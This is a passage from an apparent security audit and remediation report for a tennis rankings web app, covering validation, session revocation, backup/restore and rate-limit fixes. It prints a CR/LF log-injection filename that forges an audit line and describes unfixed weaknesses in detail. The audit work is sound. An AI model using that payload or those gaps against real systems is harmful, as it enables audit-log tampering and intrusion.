2. **Date semantics.** `isISO8601()` accepts `2024-02-30` (non-existent day) and `2024-01-01T00:00:00+23:59` (offset form), both of which then fail the `::date` cast with `22007`. Use `isISO8601({ strictMode: true })` **and** a `/^\d{4}-\d{2}-\d{2}$/` shape check, then round-trip-validate with `new Date(v+'T00:00:00Z')`.
3. **Error mapping is the real fix.** Validators will always miss *something*, so teach `utils/async-handler.ts`'s error path to map Postgres SQLSTATE `22003`/`22007`/`22P02` (and the `integer out of range` message) to `400` with a generic message, keeping `500` for genuine faults. Today `server.ts:608` sends every thrown error as `500 "Internal server error"` — the client message is already safe, but the status is wrong and the log is noisy.
4. **Cache hygiene (F-23).** `lib/redis-cache.ts:443-447` classifies `rankings:date:*` and `matches:date:*` as startup keys, and the permanent branch (`:478-482`) writes them with plain `set()` — no TTL — using the **raw request string** as the key. Normalise the key to a canonical `YYYY-MM-DD` *before* cache lookup, and give date-keyed entries a TTL anyway: a set that only grows from anonymous input must not be permanent. Verify with `redis-cli --scan --pattern 'rankings:date:*' | wc -l` before and after a day of traffic.

**F-24 additionally:** `routes/export.ts` guards `/season/:seasonId` (`:70` `/^\d+$/`) and `/lifetime`, but `GET /api/export-excel/date/:date` (`:49`) declares **no validator at all** — the raw segment goes straight into `getPlayerStatsBySpecificDate(date)` / `getMatchesByDate(date)` and therefore the same `::date` cast that produces the F-22 500s. (The response header is safe: `:60` strips everything outside `[a-zA-Z0-9-_]` before building `Content-Disposition`, so this is an input-validation gap, not header injection.) Mirror the sibling validator and normalise the value before the query.

**F-31 · Extend the same sweep to the write paths,** where an out-of-range value is worse than a 500 because it is *stored*: `routes/seasons.ts:80,119` `loseMoneyPerLoss` is `isInt({min:0})` with no max (it multiplies every loss in the season), `routes/cups.ts:486-487` cup scores have no max where matches use `{min:0,max:100}`, and `routes/cups.ts:148,194,198,326` `regulationText` / `finalResults` / `teamName` are `.isString()` with **no max length** while the season equivalent is capped at 10000. Add `max` to each `isInt`, `.isLength({max:…})` to each `isString`, and — because 72 `isInt()` calls repeat the same mistake across eight route files — enforce it centrally: a lint rule or a shared `INT_ID` / `SCORE` / `TEXT_FIELD` constant set, so the next route inherits the bounds instead of rediscovering them.

### Phase 3 — session lifecycle (est. 1 day)

**F-2 · Env accounts are irrevocable.** `lib/jwt-encryption.ts:110` issues `id: user.id || null`; `middleware/auth.ts:73,126` and `routes/auth-inline.ts:178,224` gate **every** revocation check on `user.id` being truthy. So an env-admin token can only be killed by rotating `JWT_SECRET` (which logs everyone out), and rotating `ADMIN_PASSWORD` or setting `DISABLE_ENV_ADMIN` revives nothing.
→ Back the env accounts with real `users` rows and set `DISABLE_ENV_ADMIN`/`DISABLE_ENV_EDITOR` (both flags already exist, `config/env.ts:127-128`), **or** mint a stable synthetic id (e.g. `-1`/`-2`) so `incrementTokenVersion` has a subject. Add `POST /api/admin/sessions/revoke-all`.

**F-8 · Reuse ≠ revocation.** `databases/postgresql/users.ts:159-176` rotates one row; `revokeRefreshSession` touches one hash; `jti` is minted and never consumed. On detected reuse (`rowCount !== 1` while other unrevoked rows exist for that subject) revoke **all** sessions for the subject, and alert — `rotated_at`/`replaced_by_hash` are already written, they just reach nobody.

**F-20 · Revocation latency.** `middleware/auth.ts:9-36` keeps a 30 s cache in a module-scope `Map` while `ecosystem.config.cjs` runs 2 cluster workers, and `invalidateTokenVersionCache` only clears the worker that served the admin call. Publish an invalidation over the Redis pub/sub that `lib/redis-cache.ts` already uses, and reject tokens lacking a numeric `tokenVersion` claim (`auth.ts:85` `typeof user.tokenVersion === 'number' && …` means a claim-less token is never revoked).

**F-6 · Non-expiring CSRF token.** `middleware/csrf.ts:24-48`. `csrf@3.1.0`'s `create(secret)`/`verify(secret, token)` take no options, so `{hash:true}` is inert and the "one-time, consumed" comment is wrong. Bind the CSRF secret into the access token (rotate per login, like `token_version`) so it dies with the session, and fix the comment.

### Phase 4 — backup/restore integrity (est. 1 day)

1. **F-9** Add `proxy_read_timeout`/`proxy_send_timeout` (> 600 s) to the backup/restore locations, or make restore asynchronous: return `202` + a job id and expose `GET /api/restore-status`. Today `databases/postgresql/backup.ts:132,175` allow 300 s each while the edge defaults to 60–90 s.
2. **F-10** `routes/backup.ts:601-642` — switch `memoryStorage()` to `diskStorage` into `BACKUP_ROOT`, and evaluate the `confirmRestore` text field **before** consuming the file part. One 500 MB upload against a `max_memory_restart: '200M'` PM2 worker is a self-inflicted restart.
3. **F-11** Take `pg_advisory_lock` in the restoring session (or a Redis `SETNX` guard) so two operators cannot interleave `--clean --if-exists --single-transaction`.
4. **F-19** Move `BACKUP_ROOT`/`UPLOAD_ROOT` outside the checkout (they are currently `process.cwd()/data/…` and the checkout is redeployed), add a boot sweep + age/quota, and `chmod 0600` the pre-existing `data/backups/tennis_dump_2026-08-29…dump` (still `0644`).
5. Add the missing timeout/lock regressions so CI proves the backup path end-to-end.
6. **F-36** Replace the AI endpoint's three sequential 60 s timers with **one request-level deadline**: wrap count → extract → retry (`lib/ai-parser.ts:285`, `:320`, `:325`) in a single budget shorter than the edge timeout set in Phase 4 item 1, so a request the proxy already abandoned stops spending paid tokens. Bound the **response**, not just the request: check `content-length`, then read with a byte cap before `JSON.parse` (today `:287`, `:365`, `:373` call `.json()`/`.text()` with no ceiling, and the error path *doubles* the buffering via `response.clone().text()` at `:400` before slicing to 1000 chars). Make `criticalLimiter` per-account (`userAwareKey: true`) and **essential**, so the paid quota neither blurs across a shared NAT nor fails open the moment Redis is down (same root cause as F-7).

### Phase 5 — hygiene and truth-in-documentation (est. half a day)

- **F-12** Either set `RSA_PRIVATE_KEY_PATH=keys/private_key.pem` / `RSA_PUBLIC_KEY_PATH=keys/public_key.pem` (the files exist on disk, unused) or delete the RS256 claim from docs. Today `config/env.ts:147-155` returns `HS256` because `_readRsaKey` gets an empty path, and the fallback is silent — `jwt-encryption.ts:96` only warns for an *invalid* key, not an unset one. Add a startup log line naming the active algorithm, and reject `JWT_ALGORITHM=RS256` when the keys did not load (`config.jwtAlgorithm` is computed and never consumed).
- **F-13** Fix the middleware ordering in `server.ts`: the `/tennis` rewrite (`:412-422`) is registered **after** the parser mounts (`:330-344`), so whether `app.use('/api/restore' | '/api/matches/parse-image' | '/api/csp-report', express.json({limit:…}))` matches is decided by **what nginx did to the path**, not by the application. Measured, not inferred: at the edge a 2 MB body to `/tennis/api/matches/parse-image` returns `403` CSRF — so the 12 MB parser ran, because NPMplus strips `/tennis` for that dedicated location — while the identical body at the direct origin with the prefix intact returns `413` (only the global 1 MB parser matched). Two consequences: (a) the AI endpoint works in production but is **1 MB-capped on every path where the prefix survives**, silently breaking a feature on a proxy-config change, and (b) the csp-report `1 kb` cap **never fires on any path** (900 KB JSON → `204`, proven). Either move the rewrite above the parsers, or mount the parsers on both spellings and assert the effective limit in a test per path.
- **F-14** Wire the real knobs: `middleware/rate-limiter.ts:213-214` hardcodes `(req) => req.user ? 600 : 120`, ignoring `RATE_LIMIT_ANONYMOUS_MAX=300` / `AUTHENTICATED_MAX=600`; `RATE_LIMIT_MAX_REQUESTS=120000`/`API_MAX=150000` per 10 min are effectively "no limit". Use the config values and pick numbers you actually intend.
- **F-18** Attach or delete `authLimiter` (defined `:187`, imported, passed to `routeCtx`, applied nowhere).
- **F-15/F-21** Correct `QWEN.md`: trust proxy is opt-in (`config/env.ts:179`), not auto-on. Keep the nginx `X-Forwarded-For $remote_addr` **overwrite** (that single line is what makes every per-IP control trustworthy) and add a startup assertion that logs a loud warning if `TRUST_PROXY` is on while `req.ip` resolves to the proxy address. Also document the editor's real privilege set, and fix `docs/mobile-app-api-handoff.md` (`csrfSessionId` is dead).
- **F-16** Reuse the existing `withheldImageFields` helper in `routes/seasons.ts` / `routes/cups.ts`; expose `has_conclusion_image` instead (the UI only tests truthiness).
- **F-17** Log a fixed string plus a redacted length, not `error.message`, from `readToken` (`lib/jwt-encryption.ts:55`). The same rule applies one level up: see F-25.
- **F-25** `routes/backup.ts:676,707` return `details: error.message` on restore failure. That is the one place in the API where raw Postgres / `pg_restore` text reaches a client, and the input is a 100 %-attacker-controlled archive, so the message can carry object names, schema names and container paths. Return a fixed string plus a correlation id and keep the detail server-side. Separately, `:651` writes `upload.originalname` into an audit line through `console.log` — the only unescaped attacker-controlled field in the log path. A crafted multipart filename (`x\r\n[2026-12-13 09:00:00] RESTORE OK`) forges a line in pm2 stdout, which is the operator's only restore audit. Sanitize to a basename (`path.basename`, strip CR/LF) before logging — and note the filename is never used for storage (the archive is streamed from stdin), so sanitizing costs nothing.
- **F-26** `getLogStats` aggregates `entry.ip || entry.clientIp`, but `access-logger.ts` writes the field as `clientIP`, so the admin dashboard's top-IP panel is permanently empty and reads as "no traffic" during an incident — the worst possible failure mode for a monitoring surface. Fix the key, and add a unit test that feeds a real log entry shape through the aggregator (a typo like this survives review precisely because nothing asserts the shape).

### Phase 6 — domain integrity (editor-privileged, so lower urgency but these corrupt *rankings*, not just logs) (est. half a day)

**F-27 · Make the eligibility check mean something.** `routes/matches.ts:156` treats an empty roster as "everyone is eligible", and `POST /api/seasons/:id/players` can empty the roster in one request, so the rule is attacker-reversible. Replace the escape hatch with an explicit legacy condition — e.g. apply the check whenever the season has ever had a roster (`season_players` row count, or a `roster_locked` flag set on first assignment) — and always validate that each submitted id exists in `players` and belongs to **this** season. The FK at `schema.ts:65-68` only proves existence, not membership, which is exactly the hole.

**F-28 · One validator chain, reused.** Build `validateMatchPayload` once and attach it to bulk-create as `body('matches.*.seasonId').isInt({min:1,max:2147483647})`, `body('matches.*.playDate').isISO8601({strictMode:true})`, etc. — express-validator handles dotted paths, so this is a ~10-line change that replaces the hand-rolled loop checks. Add the missing distinctness rule to the shared chain (`duo` requires 4 distinct ids, `solo` requires `player1Id !== player3Id`) so POST, PUT and bulk cannot diverge again.

**F-29 · Push the lifecycle rules into SQL.** `endSeason` → `… WHERE id = $3 AND is_active = true` and report `rowCount === 0` as `409 Season already ended`; `addMatch` / bulk insert → join `seasons` and refuse `is_active = false` unless the caller passes an explicit `allowBackfill: true` (admin only). Do the same for `play_date` outside `start_date`/`end_date`. A `CHECK` on `play_date` cannot express the season window, so this must stay application-level — but a single `WHERE` clause in the insert statement is stronger than any UI guard.

**F-30 · Symmetric validation + safe sheet names.** Give `PUT /api/seasons/:id` the same `.trim().matches(...)` chain as POST (`routes/seasons.ts:75` vs `:115`). In `truncateSheetName` (`utils/excel-helper.ts:186`), strip `: \ / ? * [ ]` and surrounding quotes before truncating, and dedupe names (Excel rejects two sheets with the same truncated name — three seasons starting with the same 28 characters collide today).

**F-32 · Guard the irreversible and the duplicable.** Require `confirmDelete: true` on `DELETE /api/players/:id` (it deletes all match history, `databases/postgresql/players.ts:34-42`) and show the affected match count in the UI confirmation. For double-submission, either add a partial unique index — `CREATE UNIQUE INDEX ON matches (season_id, play_date, player1_id, player3_id, COALESCE(player2_id,0), COALESCE(player4_id,0))` — or keep it intentional and document that re-entering a fixture is an edit, not a correction.

**F-34 · Decide the winner from the scores, not from the client.** Add one rule inside `validateMatchPayload` (`routes/matches.ts:124`) — `winningTeam === 1 ⇒ team1Score > team2Score`, and the mirror — so POST, PUT and (once reused, F-28) bulk all inherit it. Back it in the schema for new installs: `CHECK (winning_team = 1 AND team1_score > team2_score OR winning_team = 2 AND team2_score > team1_score)` on `matches` (`schema.ts:69-71` declares all three as bare `INTEGER NOT NULL`). Before adding the constraint, count the existing disagreement — `SELECT count(*) FROM matches WHERE (winning_team = 1 AND team1_score <= team2_score) OR (winning_team = 2 AND team2_score <= team1_score)` — because those rows are what the standings currently overstate; the backfill is `winning_team = (team1_score > team2_score)::int + 1`, and it changes historical points, so review it rather than run it blind.

**F-33 · Never mark a knockout match complete without a winner.** In `updateCupMatchScore` (`databases/postgresql/cups.ts:283`), set `status = 'completed'` **only** when a winner exists; on equal scores keep `in_progress` and return an explicit `draw: true` so the UI can ask for a decider instead of silently caching a bracket that cannot advance. `roundComplete` (`:312`) must count matches completed **with** a `winner_participant_id`, otherwise it tells the frontend the round is ready for an `advanceRound` that has nobody to advance — today `roundComplete: true` + `winnerId: null` is a state the UI has no branch for.

**F-35 · Put the missing limiters back.** `conditionalRateLimit(createLimiter)` on `POST /api/matches/bulk-create` and `PUT /api/matches/:id`, copying the pattern already applied at `routes/matches.ts:201` and `:326`. Then make the two knobs agree: the 200-row cap (`:381`) and the per-account request budget should be derived from one constant, so "200 rows × unlimited requests" cannot be the effective policy. Delete `seasonPlayerIdsSet` (`:392-398`) if it stays unused — dead code in a hot path reads like a bug.

### Explicitly out of scope (already adequate)

JWT signature/algorithm handling, refresh-token hashing (`CHAR(64)` SHA-256) and rotation plumbing, upload validation chain, path containment (`resolve` + `startsWith(root+sep)`, unit-tested), traversal handling, CORS/Host validation, cache-control/Vary posture, Excel export cell typing (no formula/CSV injection channel — see §3), bulk-import transactionality (`BEGIN`/`COMMIT`/`ROLLBACK`, 200-row cap), SSRF, dependency versions, and CI (npm audit + Trivy both blocking).

---

## 5. Not verified (needs privileged access)

1. Whether `tennis_user` really has `rolsuper = true` in the **production** container (F-1's precondition). One command settles it: `docker exec tennis-postgres psql -U "$DB_USER" -tAc "SELECT rolname,rolsuper FROM pg_roles WHERE rolname=current_user"`.
2. Whether production uses DB users or the env bootstrap accounts (F-2's blast radius).
3. `client_max_body_size` and `proxy_read_timeout` in NPMplus's **generated** config (F-9/F-10) — not in this repo.
4. Whether guest `devices` rows actually receive FCM broadcasts (F-5's disclosure claim).
5. Log rotation for PM2/journald (F-3's blast radius) and CrowdSec scenario coverage for bare `/api` and `/uploads`.
6. Coverage: frontend XSS and bundle exposure **swept and clean** (§3), SQL-layer injection **swept and clean** (§3), domain/business-logic validation **swept** (F-27…F-32). Still unverified without privileged access or credentials: anything requiring an editor/admin session (F-2, F-9, F-10, F-11, F-24, F-25, F-27…F-32 are all code-verified only), CrowdSec's actual verdict on a sustained write-rate probe against the bare `/api` namespace, and whether guest `devices` rows receive FCM broadcasts (§5.4).
7. Whether the AI parser is enabled at all in production (`AI_MODEL` + `AI_API_KEY` set?) and whether `AI_REQUEST_TIMEOUT_MS` has been tuned — F-36's cost claim assumes it is on. Likewise `RATE_LIMIT_WINDOW_MS`: F-35's row-amplification figure and F-14's "≈ no limit" both scale with it, and it is not in the repo's `.env.example`.
8. Minor CSP inconsistency (info, not a vulnerability): `script-src` admits `https://static.cloudflareinsights.com` but `connect-src 'self'` blocks that beacon's `POST` back to `cloudflareinsights.com`. If the analytics beacon is expected to work, add its endpoint to `connect-src`; if it is not used, drop the `script-src` entry to shrink the allow-list.

---

## 6. Remediation status (implemented 2026-12-13, same day)

Everything below was implemented and validated **locally only** — this box has no
Postgres or Redis reachable, so every claim is `npm run check` (ESLint + `tsc -b` +
Vitest + both builds) and route-level tests that stub `db`. **Nothing has been
re-run against `hungsanity.com/tennis` yet**; the PoCs in §2 are expected to flip to
`429`/`401`/`403`/`400` after deploy, which is the thing to verify.

### Fixed in code

| # | What changed | Where |
|---|---|---|
| F-3 | `skip` no longer lists `/api/csp-report` — that single line made **every** limiter built by the factory, including `cspReportLimiter` itself, skip the endpoint. Now 30/min/IP, fail-closed | `middleware/rate-limiter.ts` |
| F-5 | `POST /api/devices/register` → `authenticateToken, requireEditor` (README:286 already said Editor+); the CSRF exemption was removed with it | `routes/devices.ts`, `middleware/csrf.ts` |
| F-7 | New `failClosed` option (deliberately separate from `essential`, which only gates `DISABLE_RATE_LIMITING`). Login, refresh, devices, general/api/smart, CSP reports and `criticalLimiter` now answer `503` instead of running unthrottled when the counter store is down | `middleware/rate-limiter.ts` |
| F-13 | Body-limit and timeout mounts registered for **both** spellings (`/api/…` and `/tennis/api/…`) via `apiPathVariants()` / `useJsonLimit()`, so the 12 mb parse cap, 50 mb restore cap and 1 kb CSP-report cap apply whichever way the proxy rewrote the path | `server.ts` |
| F-14 | `initLimiter` limit now derives from `RATE_LIMIT_ANONYMOUS_MAX` / `RATE_LIMIT_AUTHENTICATED_MAX` (was hardcoded `600 : 120`) | `middleware/rate-limiter.ts` |
| F-16 | `withUploadMetaHidden()` strips `*_image_filename` / `*_storage_path` for non-admins on `/api/seasons`, `/active`, `/active-one` and `/api/init` — applied **after** the Redis read so the first caller cannot decide what an admin sees. This one is preventive: live the values were all `null` | `utils/season-visibility.ts`, `routes/seasons.ts`, `routes/system.ts` |
| F-17 | `readToken` logs a fixed string; the duplicate `decryptJWT` (and its `console.error(error)`) is gone | `lib/jwt-encryption.ts`, `lib/security-helpers.ts` |
| F-18 | Dead `authLimiter` deleted (defined, imported, passed to `routeCtx`, attached to nothing); the csp self-skip is F-3 | `middleware/rate-limiter.ts`, `server.ts` |
| F-19 | Uploaded archive created `0600` (was umask `0644`) like the `pg_dump` files; `BACKUP_ROOT` outside the checkout documented | `routes/backup.ts`, `.env.example` |
| F-22 | `ID_RANGE = {min:1, max:2147483647}` at all 73 id validators (the 16 remaining `isInt({…})` are deliberate ranges — scores, page sizes, offsets); every `.isISO8601()` replaced by `.custom(isCalendarDay)` because validator 13.15.35 accepts `2024-02-30` **even with `strictMode`**; plus a global SQLSTATE map (22xxx→400, 23505/23503→409, 23514→400) so no driver text reaches a client | `utils/param-validators.ts`, `routes/*`, `utils/async-handler.ts`, `server.ts` |
| F-23 | `rankings:date:*` / `matches:date:*` are no longer classified as startup-cache, so they get the normal 24 h TTL instead of `set()` with no expiry | `lib/redis-cache.ts` |
| F-24 | `GET /api/export-excel/date/:date` validated as a calendar day; `/season/:seasonId` gained the integer ceiling (`/^\d+$/` had let `99999999999` reach an `integer` column) | `routes/export.ts` |
| F-25 | Restore failures return a `restoreId`, never `error.message`; the multipart filename is basenamed and stripped of control characters before it reaches the audit line | `routes/backup.ts` |
| F-26 | Stats aggregate `entry.clientIP` (the field that is actually written), so the traffic panel stops reporting one blank row | `access-logger.ts` |
| F-27 | An empty roster is no longer "everyone is eligible": the ids are still checked to exist in `players` | `routes/matches.ts` |
| F-28 | `POST /api/matches/bulk-create` gained the full chain (`matches.*.…` incl. `isInt(ID_RANGE)`, `isArray({min:1,max:200})`, `.toInt()` so the in-loop numeric checks are real) plus the distinctness rule that POST/PUT already had | `routes/matches.ts` |
| F-29 | `seasonGateForNewMatches()` refuses writes into an ended season or outside `start_date`/`end_date` unless `allowEndedSeason:true`, and only an admin may pass it — wired into POST **and** bulk. `POST /:id/end` now 404s, 409s when already ended, and 400s on an end date before the start | `routes/matches.ts`, `routes/seasons.ts` |
| F-30 | `PUT /api/seasons/:id` enforces the same name charset as POST (plus `.trim()`); sheet names are stripped of `: \ / ? * [ ]` and leading/trailing quotes and deduped before truncation | `routes/seasons.ts`, `utils/excel-helper.ts` |
| F-31 | `regulationText`≤20000, `finalResults`≤10000, `teamName`≤255, `loseMoneyPerLoss`≤1e9, cup scores `{0,100}`, `orderedIds`≤500 (the ceiling `reorderCupParticipants` enforces), `playerIds`≤1000; cup create/patch reject a reversed window | `routes/cups.ts`, `routes/seasons.ts` |
| F-32 | `DELETE /api/players/:id` requires `confirmDelete` (`409 requiresConfirmation` otherwise), the SPA sends it after its own confirm, and the copy now names the cascade | `routes/players.ts`, `src/features/players/PlayersFeature.tsx` |
| F-33 | Equal scores are refused with `409 {draw:true}`; `status='completed'` is written **only** when a winner exists, a stale winner is cleared on a tie, and `roundComplete` counts a winner-less `completed` row as pending | `routes/cups.ts`, `databases/postgresql/cups.ts` |
| F-34 | `winningTeam` must agree with the scores on POST/PUT (custom validator) and in the bulk loop | `routes/matches.ts` |
| F-35 | New `updateLimiter` on `PUT /api/matches/:id`; `createLimiter` on `bulk-create` | `middleware/rate-limiter.ts`, `routes/matches.ts` |
| F-36 | One `AbortSignal.timeout` per **parse**, shared by count → extract → retry (was a fresh 60 s timer per call); provider bodies bounded by `content-length` **and** a streamed 2 MiB cap, including the `clone()` error path; `criticalLimiter` per-account and fail-closed | `lib/ai-parser.ts`, `middleware/rate-limiter.ts` |
| F-11 | `pg_try_advisory_lock(hashtext('tennis-file-restore'))` held on its own pooled connection across the spawn → concurrent restore gets `409`. Advisory, so it spans both PM2 workers | `databases/postgresql/backup.ts`, `routes/backup.ts` |
| F-12 | The self-referential `jwtAlgorithm` IIFE (which re-read both key files and used its own length thresholds) replaced by one honest flag; startup now warns when the RSA paths are unset as well as when they are unreadable; key generation documented | `config/env.ts`, `.env.example` |
| F-21 | `QWEN.md`: trust proxy is opt-in, and the editor's real privilege set. Mobile handoff: `csrfSessionId` removed (that machinery is now deleted, not just undocumented) and the `confirmDelete` contract written down | `QWEN.md`, `docs/mobile-app-api-handoff.md` |
| — | Dead `seasonPlayerIdsSet`, `authLimiter`, `deriveCSRFSecret`, `encryptJWT`/`decryptJWT`, `issueCSRFCookie`/`ensureCSRFCookie`/`regenerateSession`/`verifyCSRFToken` removed; 39 new tests | `routes/matches.ts`, `lib/security-helpers.ts`, `tests/unit/` |

### Fixed but needing one deployment step

| # | Deployment step |
|---|---|
| F-1 | Set `DB_RESTORE_USER=tennis_restore` in the production `.env` and provision it with `migrations/16-db-restore-role.sql`. The code already prefers it (`resolveToolRole`, unit-tested) — the gap was that the variable was never set, so the uploaded archive was replayed as `DB_USER`. Until then the restore endpoint replays a 100 %-attacker-controlled archive as whatever role the app connects with |
| F-9 | Reload nginx/NPMplus so the new `proxy_read_timeout` (330s dump, 660s restore) and `client_max_body_size` (14m parse, 12m images, 512m `.dump`) actually apply — and confirm NPMplus did not regenerate the location blocks from its own template (§5.3) |

### Deliberately not fixed here

| # | Why |
|---|---|
| F-2, F-8, F-20, F-6 | Session-lifecycle redesign (Phase 3), and each needs a decision before code: whether env accounts become DB rows so they can be revoked (F-2); revoking the whole family on refresh reuse plus a session inventory (F-8); publishing token-version invalidation over the Redis pub/sub that `lib/redis-cache.ts` already runs, and rejecting tokens with no numeric `tokenVersion` claim (F-20); binding the CSRF secret into the access token, which changes what every client must do (F-6) |
| F-10 | `memoryStorage()` → `diskStorage` into `BACKUP_ROOT` plus evaluating `confirmRestore` **before** the file part is consumed. Partly bounded meanwhile: `criticalLimiter` is now per-account and fail-closed, so one account cannot queue unbounded 500 MB uploads |
| F-4 | Anonymous reads of the public dataset are how this site works — the rankings page has no login. Left as accepted risk; the README now states that Anubis guards only the document, so the API's protection is the app's own auth, CSRF and rate limiting |
| F-15 | The nginx template already overwrites `X-Forwarded-For` with `$remote_addr`; the residual exposure is reachability of port 3001 itself, which is a host firewall question, not a code change |
| F-32 (index) | A partial unique index on `(season_id, play_date, player1_id, player3_id, COALESCE(player2_id,0), COALESCE(player4_id,0))` needs the duplicate count first — re-entering a fixture may be intentional. Documented instead |
| F-34 (CHECK) | The `CHECK` constraint and the `winning_team = (team1_score > team2_score)::int + 1` backfill change **historical** points, so they need the disagreement count and a review, not a blind migration. Application rule enforced now; schema constraint deferred |
| F-19 (existing file) | `chmod 600 data/backups/tennis_dump_2026-08-29*.dump` on the host — the repo now creates dumps `0600`, but it cannot change a file that is already world-readable in production |

